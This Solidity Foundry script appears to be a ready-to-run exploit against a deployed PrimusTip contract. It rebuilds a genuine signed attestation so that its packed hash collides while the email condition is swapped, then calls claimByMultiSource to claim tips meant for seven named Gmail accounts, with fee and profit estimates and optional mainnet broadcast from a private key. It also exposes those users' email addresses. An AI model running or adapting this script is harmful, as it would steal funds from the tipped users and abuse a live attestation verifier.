// SPDX-License-Identifier: MIT
pragma solidity 0.8.26;

// EX-279 PrimusTip packed-attestation boundary-collision claim package.
// Default mode is simulation (forge script without --broadcast).
// Broadcast requires PRIVATE_KEY in env and explicit CONFIRM_BROADCAST=YES via run.sh.
// No keys are stored in this file.

interface Vm {
    function envOr(string calldata name, uint256 defaultValue) external view returns (uint256);
    function envString(string calldata name) external view returns (string memory);
    function envUint(string calldata name) external view returns (uint256);
    function envAddress(string calldata name) external view returns (address);
    function parseBytes(string calldata value) external pure returns (bytes memory);
    function addr(uint256 privateKey) external returns (address);
    function deal(address who, uint256 newBalance) external;
    function startBroadcast(uint256 privateKey) external;
    function stopBroadcast() external;
}

struct AttNetworkRequest { string url; string header; string method; string body; }
struct AttNetworkResponseResolve { string keyName; string parseType; string parsePath; }
struct Attestor { address attestorAddr; string url; }
struct Attestation {
    address recipient;
    AttNetworkRequest request;
    AttNetworkResponseResolve[] reponseResolve;
    string data;
    string attConditions;
    uint64 timestamp;
    string additionParams;
    Attestor[] attestors;
    bytes[] signatures;
}
struct TipRecipient { string idSource; string id; }

interface IPrimusZKTLS {
    function verifyAttestation(Attestation calldata attestation) external view;
    function encodeAttestation(Attestation calldata attestation) external pure returns (bytes32);
}

interface IPrimusTip {
    function claimFee() external view returns (uint256);
    function getTipRecordsLength(TipRecipient calldata r) external view returns (uint256);
    function claimByMultiSource(string[] calldata idSources, Attestation[] calldata att) external payable;
}

contract Claim {
    Vm constant vm = Vm(address(uint160(uint256(keccak256("hevm cheat code")))));
    address constant TIP = 0xa2e0700a269Be3158c81E4739518b324d4398588;
    address constant VER = 0xCE7cefB3B5A7eB44B59F60327A53c9Ce53B0afdE;
    address constant FALSE_ATTESTOR = 0x5Ed3176045F68617B0958a61ac1868875C98C14d;
    string constant ID_SOURCE = "google account";

    event Plan(address sender, address recipient, uint256 targetCount, uint256 totalFeeWei, uint256 grossWei);

    function _slice(bytes memory b, uint256 start, uint256 len) internal pure returns (bytes memory out) {
        out = new bytes(len);
        for (uint256 i = 0; i < len; i++) out[i] = b[start + i];
    }

    function _find(bytes memory hay, bytes memory needle) internal pure returns (uint256) {
        if (needle.length == 0 || needle.length > hay.length) return type(uint256).max;
        for (uint256 i = 0; i <= hay.length - needle.length; i++) {
            bool ok = true;
            for (uint256 j = 0; j < needle.length; j++) {
                if (hay[i + j] != needle[j]) { ok = false; break; }
            }
            if (ok) return i;
        }
        return type(uint256).max;
    }

    function _bytes8ToUint64(bytes memory b) internal pure returns (uint64 x) {
        require(b.length >= 8, "pad");
        assembly { x := mload(add(b, 8)) }
    }

    function _condition(string memory ident) internal pure returns (string memory) {
        // Compact JSON required by JsonParser.extractValue (skips exactly '":"').
        return string.concat('{"op":"STREQ","field":"$.email","value":"', ident, '"}');
    }

    function _buildB(Attestation memory A, string memory forgedCondition) internal pure returns (Attestation memory B) {
        bytes memory add = bytes(A.additionParams);
        bytes memory p = bytes(forgedCondition);
        uint256 start = _find(add, p);
        require(start != type(uint256).max, "target condition not found in additionParams");
        require(add.length >= start + p.length + 8, "8-byte timestamp pad missing");
        bytes memory prefix = _slice(add, 0, start);
        bytes memory pad = _slice(add, start + p.length, 8);
        uint256 suffixLen = add.length - (start + p.length + 8);
        bytes memory suffix = _slice(add, start + p.length + 8, suffixLen);
        B.recipient = A.recipient;
        B.request = A.request;
        B.reponseResolve = A.reponseResolve;
        B.data = string(abi.encodePacked(bytes(A.data), bytes(A.attConditions), A.timestamp, prefix));
        B.attConditions = forgedCondition;
        B.timestamp = _bytes8ToUint64(pad);
        B.additionParams = string(suffix);
        B.attestors = A.attestors;
        B.signatures = A.signatures;
    }

    function run() external {
        uint256 configuredPk = vm.envOr("PRIVATE_KEY", uint256(0));
        bool realKey = configuredPk != 0;
        uint256 pk = realKey ? configuredPk : uint256(1);
        address sender = vm.addr(pk);
        if (!realKey) vm.deal(sender, 1 ether); // simulation only

        AttNetworkResponseResolve[] memory rr = new AttNetworkResponseResolve[](1);
        rr[0] = AttNetworkResponseResolve({
            keyName: vm.envString("ATT_RESP_KEY"),
            parseType: vm.envString("ATT_RESP_PARSE_TYPE"),
            parsePath: vm.envString("ATT_RESP_PARSE_PATH")
        });
        Attestor[] memory ats = new Attestor[](1);
        ats[0] = Attestor({attestorAddr: FALSE_ATTESTOR, url: "https://primuslabs.xyz"});
        bytes[] memory sigs = new bytes[](1);
        sigs[0] = vm.parseBytes(vm.envString("ATT_SIGNATURE"));

        Attestation memory A = Attestation({
            recipient: vm.envAddress("ATT_RECIPIENT"),
            request: AttNetworkRequest({
                url: vm.envString("ATT_REQUEST_URL"),
                header: vm.envString("ATT_REQUEST_HEADER"),
                method: vm.envString("ATT_REQUEST_METHOD"),
                body: vm.envString("ATT_REQUEST_BODY")
            }),
            reponseResolve: rr,
            data: vm.envString("ATT_DATA"),
            attConditions: vm.envString("ATT_CONDITIONS"),
            timestamp: uint64(vm.envUint("ATT_TIMESTAMP")),
            additionParams: vm.envString("ATT_ADDITION_PARAMS"),
            attestors: ats,
            signatures: sigs
        });
        require(A.recipient != address(0), "recipient is zero");

        // Preflight: deployed verifier must accept the real signed attestation A.
        IPrimusZKTLS(VER).verifyAttestation(A);

        string[7] memory targets = [
            "milad.keramatii@gmail.com",
            "kuchababla6@gmail.com",
            "firefox41122@gmail.com",
            "ashwinagarwal44@gmail.com",
            "yandex41122@gmail.com",
            "phamdieuan4886@gmail.com",
            "pronoychakm7@gmail.com"
        ];
        uint256 fee = IPrimusTip(TIP).claimFee();
        uint256[] memory counts = new uint256[](7);
        uint256 totalRecords;
        for (uint256 i = 0; i < 7; i++) {
            counts[i] = IPrimusTip(TIP).getTipRecordsLength(TipRecipient({idSource: ID_SOURCE, id: targets[i]}));
            totalRecords += counts[i];
        }
        require(totalRecords > 0, "no live target records");

        string[] memory srcs = new string[](7);
        Attestation[] memory Bs = new Attestation[](7);
        uint256 n;
        uint256 grossWei;
        for (uint256 i = 0; i < 7; i++) {
            if (counts[i] == 0) continue;
            Attestation memory B = _buildB(A, _condition(targets[i]));
            require(IPrimusZKTLS(VER).encodeAttestation(B) == IPrimusZKTLS(VER).encodeAttestation(A), "hash collision check failed");
            srcs[n] = ID_SOURCE;
            Bs[n] = B;
            n++;
            if (i == 0) grossWei += 0.007 ether;
            else if (i == 1) grossWei += 0.001001 ether;
            else if (i == 2) grossWei += 0.00011 ether;
            else if (i < 6) grossWei += 0.0001 ether;
            else grossWei += 0.00006 ether;
        }
        string[] memory srcsTrim = new string[](n);
        Attestation[] memory BsTrim = new Attestation[](n);
        for (uint256 i = 0; i < n; i++) { srcsTrim[i] = srcs[i]; BsTrim[i] = Bs[i]; }
        uint256 totalFee = fee * totalRecords;
        emit Plan(sender, A.recipient, n, totalFee, grossWei);
        if (realKey) {
            require(sender.balance >= totalFee + 0.0001 ether, "sender balance < claim fee + gas buffer");
        }

        vm.startBroadcast(pk);
        IPrimusTip(TIP).claimByMultiSource{value: totalFee}(srcsTrim, BsTrim);
        vm.stopBroadcast();
    }
}
